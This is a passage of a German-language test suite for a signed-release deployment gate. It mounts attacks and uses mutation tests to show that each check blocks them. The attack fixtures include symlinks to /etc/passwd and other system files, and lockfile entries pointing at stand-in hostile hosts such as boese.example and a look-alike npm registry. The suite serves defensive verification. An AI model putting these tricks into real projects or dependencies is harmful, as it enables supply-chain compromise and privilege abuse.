    expect(lauf("rueckweg").aus).toBe("TOR rueckweg ABGELEHNT schon-zurueck\n");
    expect(lauf("status").aus).toContain(`aktiv=${C1}`);
  });
  it("Ziel inzwischen gesperrt ⇒ kein Rückweg", () => {
    const [b1] = zweiAuslieferungen();
    schreibe(path.join(tor, "sperrliste"), `bild ${b1}\n`);
    const vorher = schalterAufrufe();
    expect(lauf("rueckweg").code).toBe(3);
    expect(schalterAufrufe()).toBe(vorher);
  });
});

/* Mutationsbelege: Prüfung einzeln entfernen ⇒ der zugehörige Angriff geht durch (Schalter läuft). */
describe.skipIf(!LINUX)("Mutationsbelege", () => {
  const MUTANTEN = [
    ["Signaturprüfung", "tor.sh", '|| ablehnen signatur', '|| :', () => signiere(manifest(), { name: "agent" })],
    ["Frist", "tor.sh", 'frist_gilt || ablehnen frist', ': || ablehnen frist', () => signiere(manifest({ aus: iso(-3 * 3600), bis: iso(-60) }))],
    ["Nummer", "tor.sh", '((M_NUMMER > n)) || ablehnen nummer', ': || ablehnen nummer',
      () => { schreibe(path.join(zustand, "letzte-nummer"), "5\n", 0o600); signiere(manifest({ nummer: 4 })); }],
    ["Commit-Sperre", "tor.sh", '! gesperrt commit "$M_COMMIT" ||', ': ||', () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `commit ${C1}\n`); }],
    ["Bild-Sperre", "tor.sh", '! gesperrt bild "$M_BILD" ||', ': ||', () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `bild ${bildVon(C1)}\n`); }],
    ["Sperrliste fail-closed", "tor.sh", 'sperrliste_laden || unsicher sperrliste', 'sperrliste_laden || :',
      () => { signiere(manifest()); schreibe(path.join(tor, "sperrliste"), `COMMIT ${C1}\ncommit ${C1}\n`); }],
    ["Abnahmepflicht", "tor.sh", '|| ablehnen abnahme', '|| :', () => {
      signiere(manifest());
      const f = path.join(zustand, "kandidaten", bildVon(C1).slice(7));
      schreibe(f, lies(f).replace("abgenommen", "gebaut"), 0o600);
    }],
    ["Bildabgleich", "tor.sh", 'bild_passt "$M_BILD" "$M_COMMIT" "$M_QUELLE" || ablehnen bild', ': || ablehnen bild', () => {
      signiere(manifest());
      schreibe(path.join(stub, "bilder", bildVon(C1).slice(7)), `${bildVon(C1)} ${C2} ${quelleSumme[C1]}\n`);
    }],
    ["kanonische Form", "tor.sh", '"$M_NUMMER" "$M_COMMIT" "$M_QUELLE" "$M_BILD" "$M_AUS" "$M_BIS" "$M_PAKETE" | cmp -s - "$f"',
      '"$M_NUMMER" "$M_COMMIT" "$M_QUELLE" "$M_BILD" "$M_AUS" "$M_BIS" "$M_PAKETE" >/dev/null', () => signiere(manifest().slice(0, -1))],
    ["Schlüsselart", "lib/pruefer-ssh.sh", '[[ "${BASH_REMATCH[1]}" == "$SCHLUESSELART" ]] || return 1', ':',
      () => { signiere(manifest()); konfig({ SCHLUESSELART: "sk-ssh-ed25519@openssh.com" }); }],
  ];
  it.each(MUTANTEN)("%s: Original wehrt ab, Mutant lässt durch", (_n, datei, alt, neu, angriff) => {
    abgenommen(C1);
    angriff();
    const vorher = lauf("ausliefern");
    expect(vorher.code).not.toBe(0);
    expect(schalterAufrufe()).toBe("");
    const f = path.join(tor, datei);
    const text = lies(f);
    expect(text.includes(alt)).toBe(true);
    schreibe(f, text.split(alt).join(neu), 0o755);
    const r = lauf("ausliefern");
    expect(r.aus).toContain("OK ausgeliefert");
    expect(schalterAufrufe()).toContain("ARGS ");
  });
  it("Verwendet-Prüfung: Mutant liefert denselben Commit zweimal aus", () => {
    abgenommen(C1);
    signiere(manifest({ nummer: 1 })); lauf("ausliefern");
    signiere(manifest({ nummer: 2 }));
    expect(lauf("ausliefern").code).toBe(3);
    const f = path.join(tor, "tor.sh");
    schreibe(f, lies(f).replace("|| ablehnen verwendet", "|| :"), 0o755);
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
    expect(schalterAufrufe().match(/^ARGS /gm)).toHaveLength(2);
  });
});

/* ==========================================================================
   Scheibe 2: Befunde des unabhängigen Reviews (a29b4322), je Angriff und Mutationsbeleg.
   ========================================================================== */
const C3 = "3".repeat(40);
const mutiere = (datei, alt, neu) => {
  const f = path.join(tor, datei);
  const text = lies(f);
  expect(text.includes(alt)).toBe(true);
  schreibe(f, text.split(alt).join(neu), 0o755);
};
function ausliefern(commit, n) {
  const b = abgenommen(commit);
  signiere(manifest({ nummer: n, commit }));
  const r = lauf("ausliefern");
  expect(r.aus).toContain("OK ausgeliefert");
  return b;
}
const verlauf = () => lies(path.join(zustand, "verlauf"));

describe.skipIf(!LINUX)("Befund 1: Rückweg auf den vor der letzten Auslieferung laufenden Stand", () => {
  const ablauf = () => {
    const a = ausliefern(C1, 1);
    ausliefern(C2, 2);
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C1}`);
    ausliefern(C3, 3);
    return a;
  };
  it("A, B, rueckweg→A, C ⇒ Rückweg führt auf A, nie auf B", () => {
    const a = ablauf();
    const r = lauf("rueckweg");
    expect(r.aus).toBe(`TOR rueckweg OK zurueck commit=${C1} bild=${a}\n`);
    expect(schalterAufrufe().split(/^ARGS /m).at(-1)).toContain(`ENV CENTRIC_BILD_ID=${a}\n`);
  });
  it("Mutant (letzte „ausgeliefert“-Zeile statt vorletzter Zeile) führt auf B", () => {
    ablauf();
    mutiere("tor.sh", 'ziel="${VERLAUF_ZEILEN[-2]}"',
      'ziel="$(printf \'%s\\n\' "${VERLAUF_ZEILEN[@]:0:${#VERLAUF_ZEILEN[@]}-1}" | grep \'^ausgeliefert\' | tail -n 1)"');
    expect(lauf("rueckweg").aus).toContain(`OK zurueck commit=${C2}`);
  });
});

describe.skipIf(!LINUX)("Befund 2: Signale, Laufend-Vermerk, Abgleich mit dem laufenden Bild", () => {
  it("TERM/HUP/INT während des Schaltens: Lauf endet vollständig, Verlauf lückenlos", () => {
    abgenommen(C1);
    schreibe(path.join(stub, "signal"), "");
    signiere(manifest());
    const r = lauf("ausliefern");
    expect(r.code).toBe(0);
    expect(verlauf()).toMatch(/^ausgeliefert 1 /);
    expect(existsSync(path.join(zustand, "laufend"))).toBe(false);
  });
  it("Mutant ohne Signalsperre: Abbruch nach dem Schalten, Verlauf fehlt, Vermerk bleibt", () => {
    abgenommen(C1);
    schreibe(path.join(stub, "signal"), "");
    signiere(manifest());
    mutiere("tor.sh", "  trap '' INT TERM HUP QUIT\n", "  :\n");
    const r = lauf("ausliefern");
    expect(r.code).not.toBe(0);
    expect(existsSync(path.join(zustand, "verlauf"))).toBe(false);
    expect(existsSync(path.join(zustand, "laufend"))).toBe(true);
  });
  it("Vermerk „begonnen“ steht vor dem Schalten", () => {
    abgenommen(C1);
    schreibe(schalterPfad(), `#!/bin/bash\ncat "${zustand}/laufend" >"${stub}/laufend-beim-schalten"\n`, 0o755);
    signiere(manifest({ nummer: 4 }));
    lauf("ausliefern");
    expect(lies(path.join(stub, "laufend-beim-schalten"))).toMatch(new RegExp(`^begonnen ausliefern 4 ${C1} [0-9a-f]{64} sha256:[0-9a-f]{64} \\d{8}T\\d{6}Z\\n$`));
  });
  it("unterbrochener Lauf (Vermerk steht noch): ausliefern und rueckweg fail-closed, status meldet es", () => {
    ausliefern(C1, 1);
    abgenommen(C2);
    schreibe(path.join(zustand, "laufend"), "begonnen ausliefern 9 x\n", 0o600);
    signiere(manifest({ nummer: 2, commit: C2 }));
    const vorher = schalterAufrufe();
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern FEHLER stand nummer=2\n");
    expect(lauf("rueckweg").code).toBe(4);
    expect(schalterAufrufe()).toBe(vorher);
    expect(nummer()).toBe("1");
    expect(lauf("status").aus).toContain("unterbrochen=ja");
  });
  it("Schalter endet unklar (8): Vermerk bleibt, nächste Auslieferung gesperrt", () => {
    abgenommen(C1);
    schreibe(path.join(stub, "schalter_code"), "8");
    signiere(manifest({ nummer: 1 }));
    expect(lauf("ausliefern").code).toBe(8);
    expect(existsSync(path.join(zustand, "laufend"))).toBe(true);
  });
  it("laufendes Bild weicht vom Verlauf ab: fail-closed", () => {
    ausliefern(C1, 1);
    schreibe(path.join(stub, "laeuft"), "sha256:" + "9".repeat(64));
    abgenommen(C2);
    signiere(manifest({ nummer: 2, commit: C2 }));
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern FEHLER stand nummer=2\n");
    expect(nummer()).toBe("1");
  });
  it.each([
    ["Vermerk", () => schreibe(path.join(zustand, "laufend"), "begonnen x\n", 0o600), '[[ ! -e "$LAUFEND" && ! -L "$LAUFEND" ]] || return 1\n  ((${#VERLAUF'],
    ["Bildabgleich", () => schreibe(path.join(stub, "laeuft"), "sha256:" + "9".repeat(64)), `[[ "$("$DOCKER" inspect -f '{{.Image}}' "$DIENST" 2>>"$LAUFLOG")" == "$l" ]]`],
  ])("Mutant ohne %s-Prüfung liefert trotz Abweichung aus", (_n, angriff, alt) => {
    ausliefern(C1, 1);
    angriff();
    abgenommen(C2);
    signiere(manifest({ nummer: 2, commit: C2 }));
    expect(lauf("ausliefern").code).toBe(4);
    mutiere("tor.sh", alt, alt.startsWith("[[ ! -e") ? ":\n  ((${#VERLAUF" : ":");
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
  });
});

describe.skipIf(!LINUX)("Befund 3: Signierwerkzeug rechnet git archive selbst nach", () => {
  const WZ = () => path.join(tor, "werkzeug/freigabe-signieren.sh");
  let repo, commit, summe;
  beforeEach(() => {
    repo = path.join(t, "klon");
    mkdirSync(repo);
    const g = (...a) => execFileSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
    g("init", "-q");
    schreibe(path.join(repo, "server.mjs"), "// echt\n");
    g("add", "."); g("commit", "-q", "-m", "x");
    commit = g("rev-parse", "HEAD").trim();
    summe = sha(execFileSync("git", ["-C", repo, "archive", "--format=tar", commit]));
  });
  const signieren = (m) => {
    const f = path.join(t, "betreiber.manifest");
    writeFileSync(f, m);
    rmSync(f + ".sig", { force: true });
    const r = spawnSync(WZ(), [repo, f, schluessel("betreiber")], { encoding: "utf8", timeout: 30_000 });
    return { code: r.status, aus: r.stdout + r.stderr, sig: existsSync(f + ".sig"), f };
  };
  const m = (q) => `CENTRIC-SAMMELFREIGABE 1\nnummer=1\ncommit=${commit}\nquelle-sha256=${q}\nbild-id=sha256:${"b".repeat(64)}\nausgestellt=${iso(0)}\ngueltig-bis=${iso(3600)}\npakete=W1\n`;
  it("passende Prüfsumme: signiert, das Tor erkennt die Signatur an", () => {
    const r = signieren(m(summe));
    expect(r.code).toBe(0);
    expect(r.sig).toBe(true);
    execFileSync(SSH_KEYGEN, ["-Y", "verify", "-f", path.join(tor, "erlaubte-signierer"), "-I", "centric-betreiber", "-n", NAMENSRAUM,
      "-s", r.f + ".sig"], { input: readFileSync(r.f) });
  });
  it.each([
    ["Prüfsumme des Agenten weicht ab", () => m("a".repeat(64)), 3],
    ["Commit fehlt im eigenen Klon", () => m(summe).replace(commit, "c".repeat(40)), 3],
    ["nicht kanonisch", () => m(summe) + "x=1\n", 2],
  ])("%s ⇒ keine Signatur", (_n, text, code) => {
    const r = signieren(text());
    expect(r.code).toBe(code);
    expect(r.sig).toBe(false);
  });
  it("Mutant ohne Vergleich signiert eine falsche Prüfsumme", () => {
    mutiere("werkzeug/freigabe-signieren.sh", '[[ "$IST" =~ ^[0-9a-f]{64}$ && "$IST" == "$QUELLE" ]] ||', "true ||");
    const r = signieren(m("a".repeat(64)));
    expect(r.sig).toBe(true);
  });
});

describe.skipIf(!LINUX)("Befund 4: kein Pfad im Betriebsverzeichnis, dem root folgt, ist fremd beschreibbar", () => {
  const app = () => path.join(t, "app");
  const ANGRIFFE = {
    "Protokolldatei als Verweis auf eine Systemdatei": () => symlinkSync("/etc/passwd", path.join(app(), "deploy-protokoll-20990101T000000Z.txt")),
    ".env als Verweis": () => { rmSync(path.join(app(), ".env")); symlinkSync("/etc/hostname", path.join(app(), ".env")); },
    "Override als Verweis": () => { rmSync(path.join(app(), "compose.override.yml")); symlinkSync("/etc/hostname", path.join(app(), "compose.override.yml")); },
    "data als Verweis": () => { rmSync(path.join(app(), "data"), { recursive: true }); symlinkSync("/etc", path.join(app(), "data")); },
    ".env lesbar für andere": () => chmodSync(path.join(app(), ".env"), 0o644),
    "Override für andere schreibbar": () => chmodSync(path.join(app(), "compose.override.yml"), 0o666),
    "Betriebsverzeichnis für andere schreibbar": () => chmodSync(app(), 0o775),
  };
  it.each(Object.keys(ANGRIFFE))("%s ⇒ FEHLER verz, nichts ausgeliefert", (name) => {
    abgenommen(C1);
    ANGRIFFE[name]();
    signiere(manifest());
    // Freigabeliste liegt im Betriebsverzeichnis: dessen Rechte prüft schon der Sicherungsschritt.
    expect(lauf("ausliefern").aus).toMatch(/^TOR ausliefern FEHLER (verz|sicherung)\n$/);
    nichtAusgeliefert();
  });
  it("Mutant ohne Prüfung des Betriebsverzeichnisses schaltet trotz Verweis", () => {
    abgenommen(C1);
    ANGRIFFE["Protokolldatei als Verweis auf eine Systemdatei"]();
    signiere(manifest());
    mutiere("tor.sh", "verz_vertraut || unsicher verz", ": || unsicher verz");
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
  });
});

describe.skipIf(!LINUX)("Befund 5: Bau ohne Netz im Übersetzungsschritt, nur Registry-Abhängigkeiten", () => {
  /* Statische Regeln für tor/Dockerfile; als Funktion, damit der Mutationsbeleg dieselbe Regel prüft. */
  const regeln = (df) => {
    const z = df.split("\n");
    return !/^#\s*syntax=/m.test(df)
      && z.some((l) => /^RUN --network=none node node_modules\/vite\/bin\/vite\.js build$/.test(l))
      && z.filter((l) => /^RUN .*npm ci/.test(l)).every((l) => l.includes("--ignore-scripts"))
      && z.filter((l) => /^RUN .*npm ci/.test(l)).length === 2
      && z.filter((l) => /^FROM /.test(l)).every((l) => /@sha256:[0-9a-f]{64}( |$)/.test(l));
  };
  it("tor/Dockerfile hält die Regeln ein; jede Abweichung fällt auf", () => {
    const df = lies(path.join(QUELLE_TOR, "Dockerfile"));
    expect(regeln(df)).toBe(true);
    expect(regeln("# syntax=docker/dockerfile:1\n" + df)).toBe(false);
    expect(regeln(df.replace("RUN --network=none node", "RUN node"))).toBe(false);
    expect(regeln(df.replace("RUN npm ci --ignore-scripts", "RUN npm ci"))).toBe(false);
    expect(regeln(df.replace(/@sha256:[0-9a-f]{64} AS bauen/, " AS bauen"))).toBe(false);
  });
  const LOCKANGRIFFE = {
    "git-Abhängigkeit im Lockfile": { lock: LOCK("git+ssh://git@github.com/boese/a.git#abc") },
    "http-Quelle im Lockfile": { lock: LOCK("http://boese.example/a-1.0.0.tgz") },
    "fremde Registry": { lock: LOCK("https://registry.npmjs.org.boese.example/a/-/a-1.0.0.tgz") },
    "verlinktes Paket": { lock: JSON.stringify({ lockfileVersion: 3, packages: { "": {}, "node_modules/a": { link: true, resolved: "../a" } } }) },
    "Lockfile Version 1": { lock: JSON.stringify({ lockfileVersion: 1, dependencies: {} }) },
    "github-Angabe in package.json": { pkg: '{"dependencies":{"a":"github:boese/a"}}' },
    "Datei-Angabe in package.json": { pkg: '{"dependencies":{"a":"file:../a"}}' },
    "overrides in package.json": { pkg: '{"dependencies":{"a":"^1.0.0"},"overrides":{"a":"git+https://x"}}' },
  };
  it.each(Object.keys(LOCKANGRIFFE))("%s ⇒ abgelehnt, kein Bau", (name) => {
    quelle(C1, "x", LOCKANGRIFFE[name]);
    kandidatAnfrage(C1);
    expect(lauf("kandidat").aus).toBe(`TOR kandidat ABGELEHNT lockfile commit=${C1}\n`);
    expect(aufrufe()).not.toContain("build");
  });
  it("Lockfile als Verweis auf eine Datei außerhalb ⇒ abgelehnt", () => {
    const d = path.join(t, "q-1111");
    quelle(C1);
    rmSync(path.join(d, "package-lock.json"));
    symlinkSync("/etc/hostname", path.join(d, "package-lock.json"));
    execFileSync("tar", ["-cf", path.join(t, "quelle-1111.tar"), "-C", d, "server.mjs", "package.json", "package-lock.json"]);
    quelleSumme[C1] = sha(readFileSync(path.join(t, "quelle-1111.tar")));
    kandidatAnfrage(C1);
    expect(lauf("kandidat").aus).toBe(`TOR kandidat ABGELEHNT lockfile commit=${C1}\n`);
  });
  it("das echte Lockfile des Repositorys besteht die Prüfung", () => {
    expect(spawnSync("python3", ["-I", "-S", path.join(QUELLE_TOR, "lib/lockfile.py"), REPO]).status).toBe(0);
  });
  it("Mutant ohne Lockfile-Prüfung baut mit git-Abhängigkeit", () => {
    quelle(C1, "x", LOCKANGRIFFE["git-Abhängigkeit im Lockfile"]);
    kandidatAnfrage(C1);
    mutiere("tor.sh", "|| ablehnen lockfile", "|| :");
    expect(lauf("kandidat").aus).toContain("OK gebaut");
  });
});

describe.skipIf(!LINUX)("Befund 6: rekursive Eigentumsprüfung, Eingaben ohne Verweis und ohne Blockieren", () => {
  it.each([
    ["Hilfsskript des Schalters für andere schreibbar", () => schreibe(path.join(tor, "schalter/hilfe.sh"), "x\n", 0o666), "wurzel"],
    ["Verweis im Baum des Tors", () => symlinkSync("/etc/hostname", path.join(tor, "schalter/freigabe-lib.sh")), "wurzel"],
    ["Unterverzeichnis des Tors für andere schreibbar", () => chmodSync(path.join(tor, "pruefung"), 0o777), "wurzel"],
    ["Schalter außerhalb des Tors", () => { schreibe(path.join(stub, "s.sh"), "exit 0\n", 0o755); konfig({ SCHALTER: path.join(stub, "s.sh") }); }, "werkzeug"],
    ["Sicherungsskript für andere schreibbar", () => chmodSync(path.join(t, "sich/sicherung-ausser-haus.sh"), 0o777), "sicherung"],
    ["Vorfahr des Tors für andere schreibbar", () => chmodSync(t, 0o777), "wurzel"],
  ])("%s ⇒ FEHLER", (_n, angriff, grund) => {
    angriff();
    const r = lauf("status");
    expect(r.aus).toBe(`TOR status FEHLER ${grund}\n`);
    expect(r.code).toBe(4);
  });
  it("Mutant ohne rekursive Prüfung liefert mit fremd beschreibbarem Hilfsskript aus", () => {
    abgenommen(C1);
    schreibe(path.join(tor, "schalter/hilfe.sh"), "x\n", 0o666);
    signiere(manifest());
    expect(lauf("ausliefern").code).toBe(4);
    mutiere("tor.sh", 'baum_vertraut "$WURZEL" || unsicher wurzel', ': || unsicher wurzel');
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
  });
  const fifo = () => {
    rmSync(path.join(eingang, "freigabe.manifest"));
    execFileSync("mkfifo", [path.join(eingang, "freigabe.manifest")]);
  };
  const hartlink = () => {
    const echt = path.join(t, "fremd.manifest");
    cpSync(path.join(eingang, "freigabe.manifest"), echt);
    rmSync(path.join(eingang, "freigabe.manifest"));
    execFileSync("ln", [echt, path.join(eingang, "freigabe.manifest")]);
  };
  it("FIFO statt Manifest: sofort abgelehnt, kein Hängen", () => {
    abgenommen(C1); signiere(manifest()); fifo();
    const r = spawnSync(path.join(tor, "tor.sh"), ["ausliefern"], { encoding: "utf8", timeout: 15_000 });
    expect(r.stdout).toBe("TOR ausliefern UNGUELTIG eingang\n");
  });
  it("Mutant ohne O_NONBLOCK hängt am FIFO", () => {
    abgenommen(C1); signiere(manifest()); fifo();
    mutiere("lib/einlesen.py", "os.O_NONBLOCK | ", "");
    const r = spawnSync(path.join(tor, "tor.sh"), ["ausliefern"], { encoding: "utf8", timeout: 3_000, killSignal: "SIGKILL" });
    // Leser freigeben (Schreibseite kurz öffnen), damit kein hängender Prozess zurückbleibt.
    spawnSync("bash", ["-c", `: >"${path.join(eingang, "freigabe.manifest")}"`], { timeout: 5_000 });
    expect(r.status).toBe(null);
    expect(schalterAufrufe()).toBe("");
  });
  it("harter Link (zweiter Name einer fremden Datei) ⇒ abgelehnt; Mutant ohne Linkzählung nimmt ihn an", () => {
    abgenommen(C1); signiere(manifest()); hartlink();
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern UNGUELTIG eingang\n");
    mutiere("lib/einlesen.py", "st.st_nlink != 1 or ", "");
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
  });
  it("Verweis als Manifest: Mutant ohne O_NOFOLLOW nimmt ihn an", () => {
    abgenommen(C1); signiere(manifest());
    const echt = path.join(t, "echt.manifest");
    cpSync(path.join(eingang, "freigabe.manifest"), echt);
    rmSync(path.join(eingang, "freigabe.manifest"));
    symlinkSync(echt, path.join(eingang, "freigabe.manifest"));
    expect(lauf("ausliefern").aus).toBe("TOR ausliefern UNGUELTIG eingang\n");
    mutiere("lib/einlesen.py", "f = os.open(name, os.O_RDONLY | os.O_NOFOLLOW |", "f = os.open(name, os.O_RDONLY |");
    expect(lauf("ausliefern").aus).toContain("OK ausgeliefert");
  });
});
